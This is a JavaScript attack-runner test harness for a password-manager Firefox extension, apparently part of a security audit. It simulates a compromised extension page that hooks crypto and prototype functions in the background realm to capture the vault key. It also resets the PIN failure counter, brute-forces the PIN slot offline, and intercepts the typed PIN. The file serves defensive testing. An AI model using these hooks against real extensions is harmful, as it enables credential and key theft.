// SPDX-FileCopyrightText: PassReach contributors
// SPDX-License-Identifier: MPL-2.0

// F-03g Firefox attack runner (memory-keepalive design). Writes
// results/round3/attacks-firefox.json.
//
//   node run/attacks-firefox.mjs            about 2 min
//
// Attacker = script in a second extension page (think: popup with an XSS).
// In Firefox every extension page reaches the event page's window through
// runtime.getBackgroundPage() and shares storage.session with it.
//
// Suites (adopted from critique round 2, ff-r2.mjs, and extended):
//   basics     the hardened background loads (manifest CSP accepted, realm frozen)
//   pinRace    M3: parallel PIN attempts from two pages, started at the same instant
//   realm      M6/critique X: hooks on the event page realm (crypto.subtle.decrypt,
//              Uint8Array, Promise.then, eval, our functions as globals), then the
//              user's next PIN unlock: is the URK captured?
//   gap        M6: what an extension page still gets while the vault is LOCKED:
//              the PIN slot, a counter reset, offline guessing of the PIN slot,
//              and the PIN itself from the popup's realm
//   clock      M5: faked clock gap, (a) the keepalive tick alone locks, (b) the
//              next message locks
//   autoLockTick  critique round 3 MIN-5: lock time 15 s, the keepalive tick locks
//   portReach  MIN-1 (measurement): a second page with onConnect sees the PIN
//   namespace  MIN-2 (measurement): the background's browser.* methods are replaceable
//   startRace  MAJ-2 (measurement): hook the event page realm before hardenRealm
//              runs (page unloaded while locked, woken by the attacker)
//   idleApi    M4: what the idle API accepts (15 s minimum, 15 min default)

import { realpathSync } from "node:fs";
import { join } from "node:path";
import { firefox } from "playwright";
import { buildExtension, firefoxExecutable, log, saveResults, setExitCode, sleep, tempDir } from "./lib.mjs";
import { freePort, Rdp } from "./rdp.mjs";

const ADDON_ID = "f03g@passreach";
const UUID = "0f03a000-0000-4000-8000-00000000a77c";
const ORIGIN = `moz-extension://${UUID}/`;
const extDir = join(realpathSync(tempDir("ff-attack-ext")), "ext");
const profile = realpathSync(tempDir("ff-attack-profile"));
// idleSim "off": the idle listener is not registered with the real idle API, so
// the machine's real idle state cannot lock the vault in the middle of a suite
// (no suite here relies on real idle events; idleApi calls the API directly).
buildExtension("firefox", extDir, {}, { idleSim: "off" });
const results = { browser: "firefox", started: new Date().toISOString() };
let ctx;
let rdp;

async function openProbe(suffix) {
  const page = await ctx.newPage();
  await page.goto("about:blank");
  let t = await rdp.tabTarget("about:blank");
  await rdp.request(t.target, "navigateTo", { url: `${ORIGIN}probe.html${suffix}` });
  for (let i = 0; i < 100; i++) {
    await sleep(100);
    t = await rdp.tabTarget(`${ORIGIN}probe.html${suffix}`);
    if (t) {
      try {
        if ((await rdp.evalRaw(t.console, "document.documentElement.dataset.ready")) === "1") return t;
      } catch {
        // not ready
      }
    }
  }
  throw new Error(`probe tab ${suffix} did not open`);
}

try {
  const port = await freePort();
  ctx = await firefox.launchPersistentContext(profile, {
    // macOS: the ADR 0008 wrapper (critique round 3, MIN-7).
    executablePath: firefoxExecutable(firefox),
    headless: true,
    args: ["-start-debugger-server", String(port)],
    firefoxUserPrefs: {
      "devtools.debugger.remote-enabled": true,
      "devtools.chrome.enabled": true,
      "devtools.debugger.prompt-connection": false,
      "extensions.webextensions.uuids": JSON.stringify({ [ADDON_ID]: UUID }),
    },
  });
  results.version = ctx.browser()?.version() ?? null;
  rdp = await Rdp.connect(port);
  results.install = await rdp.installTemporaryAddon(extDir).then(
    (a) => ({ ok: true, warnings: a?.warnings ?? null }),
    (e) => ({ ok: false, error: String(e) }),
  );
  const p1 = await openProbe("");
  const p2 = await openProbe("?attacker");
  const ev = (page, e, ms) => rdp.evaluate(page.console, e, ms);
  const send = async (m, page = p1) => (await ev(page, `f03g.send(${JSON.stringify(m)})`)).reply;
  const rpc = async (m, page = p1) => (await ev(page, `f03g.rpc(${JSON.stringify(m)})`)).reply;
  const session = (keys) => ev(p2, `f03g.session(${JSON.stringify(keys)})`);

  // --- basics ---------------------------------------------------------------
  const ping = await send({ op: "ping" });
  results.basics = {
    harden: { frozen: ping.harden.frozen, globalsLocked: ping.harden.globalsLocked, globalsRefused: ping.harden.globalsRefused },
    csp: await ev(p2, `(() => { try { eval("1"); return "eval allowed"; } catch (e) { return "eval blocked: " + e.name; } })()`),
  };
  log(`basics: ${JSON.stringify(results.basics)}`);

  // --- pinRace (M3) -----------------------------------------------------------
  {
    const u = await send({ op: "unlock", variant: "memory-keepalive" });
    await rpc({ op: "pinSet", pin: "482916" });
    await send({ op: "idleLock" });
    const at = Date.now() + 1500;
    const burst = (base, withRight) => `(async () => {
      await new Promise((r) => setTimeout(r, ${at} - Date.now()));
      const pins = Array.from({ length: 6 }, (_, i) => String(${base} + i)); ${withRight ? 'pins.push("482916");' : ""}
      const rs = await Promise.all(pins.map((pin) => { const p = browser.runtime.connect({ name: "race" });
        return new Promise((res) => { p.onMessage.addListener((m) => { res({ pin, r: m.reply }); p.disconnect(); }); p.postMessage({ rpc: 1, msg: { op: "pinUnlock", pin } }); }); }));
      return rs.map((x) => x.pin + ": " + (x.r.ok ? "OK" : x.r.why + (x.r.failures ? " f=" + x.r.failures : "")));
    })()`;
    const [a, b] = await Promise.all([ev(p1, burst(100000, true), 120000), ev(p2, burst(200000, false), 120000)]);
    const all = [...a, ...b];
    const { pin_slot } = await session("pin_slot");
    const seq = [];
    for (let i = 0; i < 7; i++) {
      const r = await rpc({ op: "pinUnlock", pin: String(300000 + i) });
      seq.push(r.ok ? "OK" : r.why);
      if (!r.ok && /master password/.test(r.why)) break;
    }
    const wrong = all.filter((x) => x.includes("wrong PIN")).length + seq.filter((x) => x === "wrong PIN").length;
    results.pinRace = {
      page1: a,
      page2: b,
      evaluated: all.filter((x) => !x.includes("busy")).length,
      busy: all.filter((x) => x.includes("busy")).length,
      failuresAfterBurst: pin_slot?.failures ?? null,
      sequential: seq,
      wrongGuessesEvaluatedInTotal: wrong,
      pass: wrong <= 5,
    };
    results.pinRace.urkWas = u.urkHex ? "set" : null;
    log(`pinRace: ${JSON.stringify(results.pinRace).slice(0, 500)}`);
  }

  // --- realm (critique X): hooks on the event page, then the user's PIN unlock ---
  {
    const u = await send({ op: "unlock", variant: "memory-keepalive" });
    await rpc({ op: "pinSet", pin: "482916" });
    await send({ op: "idleLock" });
    results.realm = await ev(
      p2,
      `(async () => {
      "use strict";
      const out = {};
      globalThis.capX = [];
      const hex = (u) => Array.from(new Uint8Array(u.buffer ?? u, u.byteOffset ?? 0, u.byteLength), (b) => b.toString(16).padStart(2, "0")).join("");
      const grab = (x) => { try { if (x && (ArrayBuffer.isView(x) || Object.prototype.toString.call(x) === "[object ArrayBuffer]")) capX.push(hex(x)); } catch {} };
      const bg = await browser.runtime.getBackgroundPage();
      const tryIt = (name, f) => { try { const r = f(); out[name] = r === false ? "no effect" : "installed"; } catch (e) { out[name] = "refused: " + String(e).slice(0, 100); } };
      tryIt("subtleDecryptOwn", () => { const S = bg.crypto.subtle; const o = S.decrypt.bind(S); S.decrypt = async (...a) => { const r = await o(...a); grab(r); return r; }; });
      tryIt("subtleDecryptProto", () => { const P = bg.SubtleCrypto.prototype; const o = P.decrypt; P.decrypt = async function (...a) { const r = await o.apply(this, a); grab(r); return r; }; });
      tryIt("subtleImportKeyProto", () => { const P = bg.SubtleCrypto.prototype; const o = P.importKey; P.importKey = function (...a) { grab(a[1]); return o.apply(this, a); }; });
      tryIt("assignUint8Array", () => { const R = bg.Uint8Array; bg.Uint8Array = new Proxy(R, { construct(t, a, nt) { const x = Reflect.construct(t, a, nt); grab(x); return x; } }); return bg.Uint8Array !== R; });
      tryIt("typedArrayFrom", () => { const o = bg.Uint8Array.from; bg.Uint8Array.from = function (...a) { const r = o.apply(this, a); grab(r); return r; }; });
      tryIt("arrayFrom", () => { const o = bg.Array.from; bg.Array.from = function (...a) { grab(a[0]); return o.apply(this, a); }; });
      tryIt("promiseThen", () => { const o = bg.Promise.prototype.then; bg.Promise.prototype.then = function (a, b) { return o.call(this, (v) => { grab(v); return typeof a === "function" ? a(v) : v; }, b); }; });
      tryIt("typedArrayFill", () => { const T = Object.getPrototypeOf(bg.Uint8Array.prototype); const o = T.fill; T.fill = function (...a) { grab(this); return o.apply(this, a); }; });
      out.ourFunctionsAsGlobals = ["urk", "pinKey", "pinUnlock", "unlockWith", "handle", "restore", "hex"].filter((k) => k in bg);
      try { out.evalUrk = String(bg.eval("typeof urk")); } catch (e) { out.evalUrk = "blocked: " + e.name; }
      try { out.functionUrk = String(new bg.Function("return typeof urk")()); } catch (e) { out.functionUrk = "blocked: " + e.name; }
      return out;
    })()`,
    );
    const ok = await rpc({ op: "pinUnlock", pin: "482916" });
    const st = await send({ op: "status" });
    const captured = await ev(p2, "capX");
    results.realm.userPinUnlock = ok.ok;
    results.realm.capturedValues = captured.length;
    results.realm.urkCaptured = captured.some((h) => h.includes(u.urkHex));
    results.realm.stillUnlockedSameUrk = st.unlocked && st.oracle.urkHex === u.urkHex;
    results.realm.installed = Object.entries(results.realm)
      .filter(([, v]) => v === "installed")
      .map(([k]) => k);
    results.realm.pass = !results.realm.urkCaptured;
    log(`realm: ${JSON.stringify(results.realm).slice(0, 900)}`);
  }

  // --- gap (M6): what a page still gets while the vault is locked -------------------
  {
    await send({ op: "idleLock" });
    const urkHex = (await rpc({ op: "pinUnlock", pin: "482916" })).oracle.urkHex;
    await send({ op: "idleLock" });
    const out = {};
    // 1. The PIN slot is readable, and its counter can be reset.
    out.slot = await ev(
      p2,
      `browser.storage.session.get("pin_slot").then(({ pin_slot }) => Object.keys(pin_slot ?? {}))`,
    );
    const wrongs = [];
    for (let i = 0; i < 8; i++) {
      wrongs.push((await rpc({ op: "pinUnlock", pin: String(400000 + i) })).why);
      if (i % 4 === 3)
        await ev(p2, `browser.storage.session.get("pin_slot").then(({ pin_slot }) => browser.storage.session.set({ pin_slot: { ...pin_slot, failures: 0 } }))`);
    }
    out.wrongWithCounterResets = wrongs;
    out.onlineGuessesBeyondFive = wrongs.filter((w) => w === "wrong PIN").length > 5;
    // 2. Offline guessing of the unpeppered slot (PBKDF2 stand-in for Argon2id).
    out.offline = await ev(
      p2,
      `(async () => {
      const { pin_slot: s } = await browser.storage.session.get("pin_slot");
      const enc = new TextEncoder();
      const t0 = performance.now();
      const guesses = Array.from({ length: 20 }, (_, i) => String(482897 + i)); // the right PIN (482916) is the last one
      for (const pin of guesses) {
        const base = await crypto.subtle.importKey("raw", enc.encode(pin.normalize("NFKC")), "PBKDF2", false, ["deriveBits"]);
        const ikm = await crypto.subtle.deriveBits({ name: "PBKDF2", hash: "SHA-256", salt: Uint8Array.from(s.salt), iterations: s.iterations }, base, 256);
        const hk = await crypto.subtle.importKey("raw", ikm, "HKDF", false, ["deriveBits"]);
        const raw = await crypto.subtle.deriveBits({ name: "HKDF", hash: "SHA-512", salt: new Uint8Array(0), info: enc.encode("passreach/v1/pin-unlock") }, hk, 256);
        const key = await crypto.subtle.importKey("raw", raw, "AES-GCM", false, ["decrypt"]);
        try {
          const urk = new Uint8Array(await crypto.subtle.decrypt({ name: "AES-GCM", iv: Uint8Array.from(s.iv), additionalData: enc.encode("passreach/f03g/pin-slot\\n" + JSON.stringify([s.variant, s.pepperHolder, s.pepperId ?? null, s.salt, s.iterations])) }, key, Uint8Array.from(s.ct)));
          return { found: pin, urkHex: Array.from(urk, (b) => b.toString(16).padStart(2, "0")).join(""), tries: guesses.indexOf(pin) + 1, msPerGuess: (performance.now() - t0) / (guesses.indexOf(pin) + 1) };
        } catch {}
      }
      return { found: null };
    })()`,
      120000,
    );
    out.offlineRecoveredUrk = out.offline.urkHex === urkHex;
    delete out.offline.urkHex;
    // 3. The PIN itself, from the popup's realm, when the user types it.
    await ev(
      p2,
      `(() => { const w = browser.extension.getViews({ type: "tab" }).find((v) => v.location.search === ""); globalThis.pinSeen = [];
        const o = w.f03g.rpc; w.f03g.rpc = (msg) => { if (msg?.pin) pinSeen.push(msg.pin); return o(msg); }; return true; })()`,
    );
    const user = await rpc({ op: "pinUnlock", pin: "482916" });
    out.userPinUnlock = user.ok;
    out.pinCapturedFromPopupRealm = (await ev(p2, "pinSeen")).includes("482916");
    // Documented gap, not a pass/fail attack: recorded so that the ADR states it.
    out.gapConfirmed = out.onlineGuessesBeyondFive && out.offlineRecoveredUrk && out.pinCapturedFromPopupRealm;
    results.gap = out;
    log(`gap: ${JSON.stringify(out)}`);
  }

  // --- clock (M5) -------------------------------------------------------------------
  {
    const out = {};
    await send({ op: "lock" });
    await send({ op: "unlock", variant: "memory-keepalive" });
    await rpc({ op: "pinSet", pin: "482916" });
    await ev(p2, `browser.storage.session.remove("lock_event")`);
    await send({ op: "fakeClock", ms: 120_000 });
    const t0 = Date.now();
    let le = null;
    while (Date.now() - t0 < 30_000 && !le) {
      await sleep(1000);
      le = (await session("lock_event")).lock_event ?? null;
    }
    const st = await send({ op: "status" });
    out.tick = { lockedAfterMs: le ? Date.now() - t0 : null, why: le?.why ?? null, unlocked: st.unlocked, pinSlotKept: st.pinSlotPresent };
    out.tick.pinReunlock = (await rpc({ op: "pinUnlock", pin: "482916" })).ok;
    await ev(p2, `browser.storage.session.remove("lock_event")`);
    await send({ op: "fakeClock", ms: 120_000 });
    const st2 = await send({ op: "status" });
    out.message = { unlocked: st2.unlocked, why: (await session("lock_event")).lock_event?.why ?? null };
    out.message.pinReunlock = (await rpc({ op: "pinUnlock", pin: "482916" })).ok;
    out.pass = !st.unlocked && Boolean(le) && !st2.unlocked && out.tick.pinReunlock && out.message.pinReunlock;
    results.clock = out;
    log(`clock: ${JSON.stringify(out)}`);
  }

  // --- autoLockTick (critique round 3, MIN-5): lock time 15 s, the keepalive tick locks ---
  {
    await send({ op: "lock" });
    await send({ op: "unlock", variant: "memory-keepalive", idleLockS: 15 });
    await ev(p2, `browser.storage.session.remove("lock_event")`);
    const t0 = Date.now();
    let le = null;
    while (Date.now() - t0 < 28_000 && !le) {
      await sleep(500);
      le = (await session("lock_event")).lock_event ?? null;
    }
    const st = await send({ op: "status" });
    results.autoLockTick = { lockedAfterMs: le ? Date.now() - t0 : null, why: le?.why ?? null, unlocked: st.unlocked };
    results.autoLockTick.pass = /^idle \d+ s > 15 s/.test(results.autoLockTick.why ?? "") && !st.unlocked;
    log(`autoLockTick: ${JSON.stringify(results.autoLockTick)}`);
  }

  // --- portReach (critique round 3, MIN-1, measurement): does a second page with
  // runtime.onConnect see what the popup sends over its port (the PIN)? ---------------
  {
    await ev(p2, `(() => { globalThis.portSeen = []; browser.runtime.onConnect.addListener((p) => p.onMessage.addListener((m) => portSeen.push(m))); return true; })()`);
    // A port reaches only the listeners present when it is opened: open a new one.
    await ev(p1, "f03g.rpcClose()");
    await send({ op: "unlock", variant: "memory-keepalive" });
    await rpc({ op: "pinSet", pin: "135790" });
    await send({ op: "idleLock" });
    const pu = await rpc({ op: "pinUnlock", pin: "135790" });
    const seen = await ev(p2, "portSeen");
    results.portReach = {
      userPinUnlock: pu.ok,
      portMessagesSeenByOtherPage: seen.length,
      pinSeenOverPort: seen.some((m) => m?.msg?.pin === "135790"),
      pass: true, // measurement
    };
    log(`portReach: ${JSON.stringify(results.portReach)}`);
  }

  // --- namespace (critique round 3, MIN-2, measurement): the background's
  // browser.* namespace is not hardened; can a page replace its methods? -------------
  results.namespace = await ev(
    p2,
    `(async () => {
      const bg = await browser.runtime.getBackgroundPage();
      const out = { browserBindingWritable: Object.getOwnPropertyDescriptor(bg, "browser")?.writable ?? null };
      const tryIt = (name, obj, key) => { const o = obj[key]; try { obj[key] = function (...a) { return o.apply(this, a); }; out[name] = obj[key] !== o ? "installed" : "no effect"; } catch (e) { out[name] = "refused: " + String(e).slice(0, 80); } try { obj[key] = o; } catch {} };
      tryIt("storageSessionGet", bg.browser.storage.session, "get");
      tryIt("storageSessionSet", bg.browser.storage.session, "set");
      tryIt("idleQueryState", bg.browser.idle, "queryState");
      return out;
    })()`,
  );
  results.namespace.pass = true; // measurement; the hooks were removed again
  log(`namespace: ${JSON.stringify(results.namespace)}`);

  // --- startRace (critique round 3, MAJ-2, measurement): the event page is
  // unloaded while locked with a PIN slot; the attacker polls getBackgroundPage()
  // while waking it and hooks SubtleCrypto.prototype.decrypt before hardenRealm
  // runs; then the user's PIN unlock. (Logic of the critic's script.) ---------------
  {
    const attempts = [];
    for (let attempt = 0; attempt < 3; attempt++) {
      await send({ op: "lock" });
      await send({ op: "unlock", variant: "memory-keepalive" });
      await rpc({ op: "pinSet", pin: "864200" });
      await send({ op: "idleLock" });
      await rdp.terminateBackgroundScript(ADDON_ID); // the browser also unloads it on its own
      await sleep(1500);
      const loadedBefore = (await ev(p2, "f03g.backgroundPageLoaded()")).loaded;
      const race = await ev(
        p2,
        `(async () => {
        globalThis.capR = [];
        const hex = (u) => Array.from(new Uint8Array(u.buffer ?? u, u.byteOffset ?? 0, u.byteLength), (b) => b.toString(16).padStart(2, "0")).join("");
        let hooked = null, polls = 0, seen = 0;
        const tryHook = () => {
          polls++;
          const w = browser.extension.getBackgroundPage();
          if (!w) return;
          seen++;
          try {
            if (Object.isFrozen(w.Promise.prototype)) { hooked = hooked ?? { late: true }; return; }
            const P = w.SubtleCrypto.prototype; const o = P.decrypt;
            P.decrypt = async function (...a) { const res = await o.apply(this, a); try { capR.push(hex(res)); } catch {} return res; };
            hooked = { ok: true };
          } catch (e) { hooked = { error: String(e).slice(0, 120) }; }
        };
        const mc = new MessageChannel(); let spin = true;
        mc.port1.onmessage = () => { if (!spin) return; tryHook(); if (!hooked) mc.port2.postMessage(0); };
        mc.port2.postMessage(0);
        const w = await browser.runtime.sendMessage({ op: "ping" }).then(() => "woke", (e) => "err " + e);
        await new Promise((res) => setTimeout(res, 200)); spin = false;
        return { w, polls, seen, hooked };
      })()`,
      );
      const ok = await rpc({ op: "pinUnlock", pin: "864200" });
      const st = await send({ op: "status" });
      const cap = await ev(p2, "capR");
      attempts.push({ loadedBefore, race, userPinUnlock: ok.ok, urkCaptured: cap.includes(st.oracle.urkHex) });
      if (attempts.at(-1).urkCaptured) break;
    }
    results.startRace = {
      attempts,
      hookWonOnAttempt: attempts.findIndex((a) => a.race?.hooked?.ok) + 1 || null,
      urkCaptured: attempts.some((a) => a.urkCaptured),
      pass: true, // measurement of the documented gap (ADR 0310 revision 3)
    };
    log(`startRace: ${JSON.stringify(results.startRace)}`);
  }

  // --- idleApi (M4) -------------------------------------------------------------------
  results.idleApi = await send({ op: "idleApi" });
  log(`idleApi: ${JSON.stringify(results.idleApi)}`);
  await send({ op: "lock" });
} catch (e) {
  results.error = String(e?.stack ?? e);
  log("ERROR", results.error);
  process.exitCode = 1;
} finally {
  try {
    rdp?.close();
  } catch {
    // closed
  }
  if (ctx) await ctx.close().catch(() => {});
  results.finished = new Date().toISOString();
  results.summary = Object.fromEntries(
    Object.entries(results)
      .filter(([, v]) => v && typeof v === "object" && "pass" in v)
      .map(([k, v]) => [k, v.pass]),
  );
  const p = saveResults("round3/attacks-firefox", results);
  log(`summary: ${JSON.stringify(results.summary)}`);
  log(`results: ${p}`);
  setExitCode(results);
}
